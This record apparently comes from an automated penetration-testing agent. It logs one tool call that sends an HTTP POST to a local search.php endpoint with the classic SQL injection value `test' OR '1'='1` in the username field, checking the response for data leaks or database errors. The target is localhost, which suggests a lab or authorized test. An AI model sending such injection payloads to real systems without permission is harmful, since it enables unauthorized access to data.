# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, check for data leak or DB error in response","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"username=test' OR '1'='1","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:8080/search.php"},"identifier":"search_sqli_payload1_or","next_movements":[{"id":"search_payload_1_or_injection","op":"doing"}]}
```

